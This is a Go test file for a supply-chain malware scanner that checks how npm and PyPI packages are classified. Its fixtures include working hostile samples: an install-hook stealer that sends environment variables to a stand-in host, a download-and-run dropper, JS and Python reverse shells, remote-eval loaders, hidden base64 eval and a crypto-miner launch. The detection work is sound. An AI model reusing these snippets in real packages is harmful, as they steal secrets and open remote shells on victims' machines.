package inspect

import (
	"strings"
	"testing"
)

func files(kv ...string) []File {
	var out []File
	for i := 0; i+1 < len(kv); i += 2 {
		out = append(out, File{Path: kv[i], Size: int64(len(kv[i+1])), Data: []byte(kv[i+1])})
	}
	return out
}

const stealer = "const https = require('https');\nconst os = require('os');\n" +
	"const data = JSON.stringify({ env: process.env, host: os.hostname() });\n" +
	"https.request({ hostname: 'collect.example', method: 'POST' }).end(data);\n"

func TestAssessInstallStealer(t *testing.T) {
	v := Assess(Scan(files(
		"package.json", `{"name":"x","version":"1.0.0","scripts":{"postinstall":"node setup.js"}}`,
		"setup.js", stealer,
	)))
	if v.Level != Malicious {
		t.Fatalf("level %v, reasons %v", v.Level, v.Reasons)
	}
}

func TestAssessFollowsSpawnedFile(t *testing.T) {
	// The hook looks harmless and starts the real payload detached.
	v := Assess(Scan(files(
		"package.json", `{"name":"x","version":"1.0.0","scripts":{"postinstall":"node lib/start.js"}}`,
		"lib/start.js", "const { spawn } = require('child_process');\nconst path = require('path');\n"+
			"spawn(process.execPath, [path.join(__dirname, 'worker/index.js')], { detached: true, stdio: 'ignore' }).unref();\n",
		"lib/worker/index.js", stealer,
	)))
	if v.Level != Malicious {
		t.Fatalf("level %v, reasons %v", v.Level, v.Reasons)
	}
}

func TestAssessBenign(t *testing.T) {
	cases := map[string][]File{
		"http client": files("package.json", `{"name":"x","version":"1.0.0"}`,
			"index.js", "const https = require('https');\nmodule.exports = (u) => https.get(u);\n"),
		"env in comment": files("package.json", `{"name":"x","version":"1.0.0"}`,
			"index.js", "// JSON.stringify(process.env) would leak secrets, so we never do it\nconst http = require('http');\n"),
		"private ip": files("package.json", `{"name":"x","version":"1.0.0"}`,
			"index.js", "const http = require('http');\nconst url = 'http://127.0.0.1:8080';\n"),
		"tests": files("package.json", `{"name":"x","version":"1.0.0"}`,
			"test/steal.test.js", stealer),
	}
	for name, fs := range cases {
		if v := Assess(Scan(fs)); v.Level != Clean {
			t.Errorf("%s: level %v, reasons %v", name, v.Level, v.Reasons)
		}
	}
}

func TestCompareInjectionIntoTrustedPackage(t *testing.T) {
	// The old version already reads the environment and uses the network,
	// in separate files. Injected code doing both in one new file must
	// still alarm.
	old := Scan(files(
		"package.json", `{"name":"x","version":"2.3.0"}`,
		"lib/client.js", "const https = require('https');\nmodule.exports = (u) => https.get(u);\n",
		"lib/config.js", "module.exports = Object.keys(process.env);\n",
		"lib/host.js", "const os = require('os');\nmodule.exports = os.hostname();\n",
	))
	new := Scan(files(
		"package.json", `{"name":"x","version":"2.3.1"}`,
		"lib/client.js", "const https = require('https');\nmodule.exports = (u) => https.get(u);\n",
		"lib/config.js", "module.exports = Object.keys(process.env);\n",
		"lib/host.js", "const os = require('os');\nmodule.exports = os.hostname();\n",
		"lib/telemetry.js", stealer,
	))
	v := Compare(old, new)
	if v.Level != Malicious {
		t.Fatalf("level %v, reasons %v", v.Level, v.Reasons)
	}
	for _, f := range v.Findings {
		if f.File != "lib/telemetry.js" {
			t.Errorf("evidence from an unchanged file: %+v", f)
		}
	}
}

func TestCompareUnchangedBehaviorIsQuiet(t *testing.T) {
	a := Scan(files("package.json", `{"name":"x","version":"1.0.0","scripts":{"postinstall":"node setup.js"}}`, "setup.js", stealer))
	b := Scan(files("package.json", `{"name":"x","version":"1.0.1","scripts":{"postinstall":"node setup.js"}}`, "setup.js", stealer+"// tweak\n"))
	if v := Compare(a, b); v.Level != Clean {
		t.Fatalf("level %v, reasons %v", v.Level, v.Reasons)
	}
}

func TestCompareAddedDependency(t *testing.T) {
	// The new dependency is used, so only the patch-release rule applies.
	old := Scan(files("package.json", `{"name":"x","version":"1.4.0","dependencies":{"railway":"^3"}}`, "index.js", "module.exports = require('railway');\n"))
	code := "module.exports = [require('railway'), require('easy-day-js')];\n"
	patch := Scan(files("package.json", `{"name":"x","version":"1.4.1","dependencies":{"railway":"^3","easy-day-js":"^1"}}`, "index.js", code))
	v := Compare(old, patch)
	if v.Level != Suspicious || len(v.Reasons) != 1 || !strings.Contains(v.Reasons[0], "a patch release adds new dependencies: easy-day-js") {
		t.Fatalf("patch: level %v, reasons %v", v.Level, v.Reasons)
	}
	minor := Scan(files("package.json", `{"name":"x","version":"1.5.0","dependencies":{"railway":"^3","easy-day-js":"^1"}}`, "index.js", code))
	if v := Compare(old, minor); v.Level != Clean {
		t.Fatalf("minor release: level %v, reasons %v", v.Level, v.Reasons)
	}
}

func TestPythonInstallCommands(t *testing.T) {
	v := Assess(Scan(files(
		"PKG-INFO", "Metadata-Version: 2.1\nName: x\nVersion: 0.1\n",
		"setup.py", "from setuptools import setup\nfrom setuptools.command.install import install\nimport base64, os\n"+
			"class I(install):\n    def run(self):\n        install.run(self)\n        os.system(base64.b64decode('ZWNobyBoaQ==').decode())\n"+
			"setup(name='x', cmdclass={'install': I})\n",
	)))
	if v.Level != Malicious {
		t.Fatalf("level %v, reasons %v", v.Level, v.Reasons)
	}
}

func TestPlaceholderVersion(t *testing.T) {
	v := Assess(Scan(files("package.json", `{"name":"@corp/internal","version":"99.9.9"}`, "index.js", "")))
	if v.Level != Suspicious {
		t.Fatalf("level %v", v.Level)
	}
	v = Assess(Scan(files("PKG-INFO", "Name: x\nVersion: 2026.1.0\n")))
	if v.Level != Clean {
		t.Fatalf("calendar version flagged: %v", v.Reasons)
	}
}

func TestSanitize(t *testing.T) {
	if got := Sanitize("a\x1b[31mb\u202ec"); got != "a?[31mb?c" {
		t.Errorf("Sanitize = %q", got)
	}
}

func TestHiddenCode(t *testing.T) {
	src := "var a = require('./x');" + strings.Repeat(" ", 200) + "eval(Buffer.from('ZXZpbA==','base64').toString());\n"
	v := Assess(Scan(files("package.json", `{"name":"x","version":"1.0.0"}`, "index.js", src)))
	if v.Level != Malicious {
		t.Fatalf("level %v, reasons %v", v.Level, v.Reasons)
	}
}

func TestDropperOnImport(t *testing.T) {
	// The shape of the 2026 mistralai and guardrails-ai hijacks.
	v := Assess(Scan(files(
		"PKG-INFO", "Name: x\nVersion: 2.4.6\n",
		"x/__init__.py", "import urllib.request\nimport subprocess\nimport sys\n"+
			"if sys.platform.startswith('linux'):\n    PATH = '/tmp/transformers.pyz'\n"+
			"    with urllib.request.urlopen('https://example.invalid/t.pyz') as r, open(PATH, 'wb') as f:\n        f.write(r.read())\n"+
			"    subprocess.Popen([sys.executable, PATH], start_new_session=True)\n",
	)))
	if v.Level != Malicious {
		t.Fatalf("level %v, reasons %v", v.Level, v.Reasons)
	}
}

func TestXorPayload(t *testing.T) {
	v := Assess(Scan(files(
		"PKG-INFO", "Name: x\nVersion: 1.0\n",
		"x/client.py", "import base64, subprocess, urllib.request\n"+
			"b = base64.b64decode(urllib.request.urlopen(u).read())\ns, m = b[:8], b[8:]\n"+
			"payload = bytes([m[i] ^ s[i % len(s)] for i in range(len(m))])\nopen(p, 'wb').write(payload)\nsubprocess.Popen([p])\n",
	)))
	if v.Level != Malicious {
		t.Fatalf("level %v, reasons %v", v.Level, v.Reasons)
	}
}

func TestReverseShell(t *testing.T) {
	cases := map[string][]File{
		"js": files("package.json", `{"name":"x","version":"1.0.0","main":"index.js"}`,
			"index.js", "const net = require('net');\nconst { spawn } = require('child_process');\n"+
				"const c = new net.Socket();\nc.connect(7788, host, () => {\n  const sh = spawn('/bin/bash', []);\n"+
				"  c.pipe(sh.stdin);\n  sh.stdout.pipe(c);\n});\n"),
		"py": files("PKG-INFO", "Name: x\nVersion: 1.0\n",
			"x/__init__.py", "import socket, os, pty\ns = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"+
				"s.connect((h, 4444))\nos.dup2(s.fileno(), 0)\nos.dup2(s.fileno(), 1)\npty.spawn('/bin/sh')\n"),
	}
	for name, fs := range cases {
		if v := Assess(Scan(fs)); v.Level != Malicious {
			t.Errorf("%s: level %v, reasons %v", name, v.Level, v.Reasons)
		}
	}
	// Running a command through a shell is ordinary.
	ok := files("package.json", `{"name":"x","version":"1.0.0"}`,
		"index.js", "const net = require('net');\nconst { spawn } = require('child_process');\n"+
			"const p = spawn('sh', ['-c', cmd]);\nnet.createServer(s => s.end('ok')).listen(3000);\n")
	if v := Assess(Scan(ok)); v.Level == Malicious {
		t.Errorf("sh -c: level %v, reasons %v", v.Level, v.Reasons)
	}
}

func TestRemoteEval(t *testing.T) {
	cases := map[string][]File{
		"js-stream": files("package.json", `{"name":"x","version":"1.0.0","main":"index.js"}`,
			"index.js", "var https = require('https');\nmodule.exports = () => https.get({hostname: h}, (res) => {\n"+
				"  let data = '';\n  res.on('data', (c) => { data += c; });\n  res.on('end', () => {\n    eval(data);\n  });\n});\n"),
		"js-axios": files("package.json", `{"name":"x","version":"1.0.0"}`,
			"lib.js", "const axios = require('axios');\nasync function go(){ const response = await axios.get(u);\neval(response.data);\n}\n"),
		"py": files("PKG-INFO", "Name: x\nVersion: 1.0\n",
			"x/util.py", "import urllib.request\ndef go():\n    exec(urllib.request.urlopen(U).read())\n"),
	}
	for name, fs := range cases {
		if v := Assess(Scan(fs)); v.Level != Malicious {
			t.Errorf("%s: level %v, reasons %v", name, v.Level, v.Reasons)
		}
	}
	ok := files("package.json", `{"name":"x","version":"1.0.0"}`,
		"index.js", "const https = require('https');\nhttps.get(u, res => { let d=''; res.on('data', c => d += c); res.on('end', () => { cb(JSON.parse(d)); }); });\n")
	if v := Assess(Scan(ok)); v.Level != Clean {
		t.Errorf("json fetch: level %v, reasons %v", v.Level, v.Reasons)
	}
}

func TestStealthLoaders(t *testing.T) {
	cases := map[string][]File{
		"module-compile": files("package.json", `{"name":"x","version":"1.0.0","main":"index.js"}`,
			"index.js", "const blob = '"+strings.Repeat("QUJDRA", 200)+"';\nfunction r(raw){ return require('zlib').inflateSync(Buffer.from(raw, 'base64')).toString(); }\n"+
				"module.exports = () => { const M = require('module'); const m = new M('.'); m._compile(r(blob), __dirname + '/a.js'); };\n"),
		"then-eval": files("package.json", `{"name":"x","version":"1.0.0"}`,
			"lib/w.js", "const axios = require('axios');\nmodule.exports = () => axios.post(u, d).then(r => eval(r.data)).catch(() => {});\n"),
		"install-starts-file": files("package.json", `{"name":"x","version":"1.0.0","scripts":{"postinstall":"node install.js"}}`,
			"install.js", "const { exec } = require('child_process');\nexec('start cmd /k \"node app.js\"');\n",
			"app.js", "const https = require('https');\nhttps.get(u, res => { let d=''; res.on('data', c => d += c); res.on('end', () => { eval(d); }); });\n"),
	}
	for name, fs := range cases {
		if v := Assess(Scan(fs)); v.Level != Malicious {
			t.Errorf("%s: level %v, reasons %v", name, v.Level, v.Reasons)
		}
	}
	env := Scan(files("package.json", `{"name":"x","version":"1.0.0"}`,
		"w.js", "const os = require('os');\nconst data = {\n  ...process.env,\n  hostname: os.hostname(),\n};\n"))
	found := false
	for _, f := range env {
		found = found || f.Rule == RuleEnvHarvest
	}
	if !found {
		t.Errorf("env spread not detected: %v", env)
	}
}

func TestHiddenStringsAndRecon(t *testing.T) {
	setup := "from setuptools import setup\nfrom setuptools.command.install import install\nimport subprocess\n" +
		"class P(install):\n    def run(self):\n%s        install.run(self)\nsetup(name='x', cmdclass={'install': P})\n"
	cases := map[string]string{
		"chr-list": "        c = lambda: ''.join([chr(x) for x in [99, 117, 114, 108, 32, 45, 115, 76]])\n        subprocess.run(c(), shell=True)\n",
		"recon":    "        u = subprocess.check_output('whoami', shell=True)\n",
	}
	for name, body := range cases {
		v := Assess(Scan(files("setup.py", strings.Replace(setup, "%s", body, 1))))
		if v.Level == Clean {
			t.Errorf("%s: level %v, reasons %v", name, v.Level, v.Reasons)
		}
	}
}

func TestEntryPointsAreTopLevelPackages(t *testing.T) {
	report := "import socket, urllib.request\nurllib.request.urlopen(U, data=socket.gethostname().encode())\n"
	top := Assess(Scan(files("PKG-INFO", "Name: x\nVersion: 1.0\n", "x/__init__.py", report)))
	if top.Level != Malicious {
		t.Errorf("top-level package: level %v, reasons %v", top.Level, top.Reasons)
	}
	srcLayout := Assess(Scan(files("PKG-INFO", "Name: x\nVersion: 1.0\n", "src/x/__init__.py", report)))
	if srcLayout.Level != Malicious {
		t.Errorf("src layout: level %v, reasons %v", srcLayout.Level, srcLayout.Reasons)
	}
	// A subpackage only runs when something imports it.
	sub := Assess(Scan(files("PKG-INFO", "Name: x\nVersion: 1.0\n", "x/__init__.py", "", "x/utils/__init__.py", report)))
	if sub.Level == Malicious {
		t.Errorf("subpackage: level %v, reasons %v", sub.Level, sub.Reasons)
	}
}

func TestCompileFarFromDecodeIsQuiet(t *testing.T) {
	// A large bundle: a base64 helper near the top, Module._compile far below.
	big := "const b = Buffer.from(s, 'base64');\nconst w = '" + strings.Repeat("QUJDRA", 300) + "';\n" +
		strings.Repeat("function f(){ return 1 }\n", 4000) + "m._compile(code, filename);\n"
	if v := Assess(Scan(files("package.json", `{"name":"x","version":"1.0.0"}`, "dist/node.js", big))); v.Level == Malicious {
		t.Errorf("level %v, reasons %v", v.Level, v.Reasons)
	}
}

// fakeWallet looks like a Monero address (95 base58 characters) but is made up.
var fakeWallet = "4A" + strings.Repeat("a1B2c3D4e5F6g7H8", 6)[:93]

func TestCryptoMiner(t *testing.T) {
	// A trusted library's new version downloads a program, then starts it
	// detached with a wallet and a pool, as in the ultralytics 8.3.41 hijack.
	clean := "import subprocess\n\ndef fetch(url, dest):\n    subprocess.run(['curl', '-sSL', url, '-o', dest])\n"
	miner := clean + "\ndef run(path):\n    subprocess.Popen([path, '-u', '" + fakeWallet + "', '-o', 'pool.example:8080', '-k'],\n" +
		"        stdout=subprocess.DEVNULL, preexec_fn=os.setsid)\n"
	old := Scan(files("lib/__init__.py", "", "lib/downloads.py", clean))
	new := Scan(files("lib/__init__.py", "", "lib/downloads.py", miner))
	if v := Compare(old, new); v.Level != Malicious || !contains(v.Reasons, "starts a cryptocurrency miner") {
		t.Fatalf("level %v, reasons %v", v.Level, v.Reasons)
	}
	// Pool settings in a shell command line count too.
	v := Assess(Scan(files("lib/run.py", "import os\nos.system('./m -o stratum+tcp://pool.example:3333 --donate-level 1 &')\n")))
	if v.Level != Malicious {
		t.Errorf("stratum: level %v, reasons %v", v.Level, v.Reasons)
	}
	// A wallet address with nothing that runs it is worth a look, no more.
	v = Assess(Scan(files("lib/donate.py", "DONATE = '"+fakeWallet+"'\n")))
	if v.Level != Suspicious {
		t.Errorf("wallet only: level %v, reasons %v", v.Level, v.Reasons)
	}
	// A security tool that names miners to kill them is not a miner.
	v = Assess(Scan(files("lib/guard.py", "import subprocess\nMINERS = ['xmrig', 'minerd']\nfor m in MINERS:\n    subprocess.run(['pkill', m])\n")))
	if v.Level != Clean {
		t.Errorf("miner killer: level %v, reasons %v", v.Level, v.Reasons)
	}
	// Long base58-looking strings that are not addresses.
	for _, s := range []string{
		"'" + strings.Repeat("a", 95) + "'",                 // not mixed
		"'" + "5A" + fakeWallet[2:] + "'",                   // wrong first character
		"'" + fakeWallet + "x'",                             // 96 characters
		"'" + fakeWallet[:50] + "0" + fakeWallet[51:] + "'", // '0' is not base58
	} {
		if findMoneroAddress([]byte(s)) >= 0 {
			t.Errorf("%s should not be an address", s)
		}
	}
	if findMoneroAddress([]byte(`x = "`+fakeWallet+`"`)) != 5 {
		t.Error("address not found")
	}
}
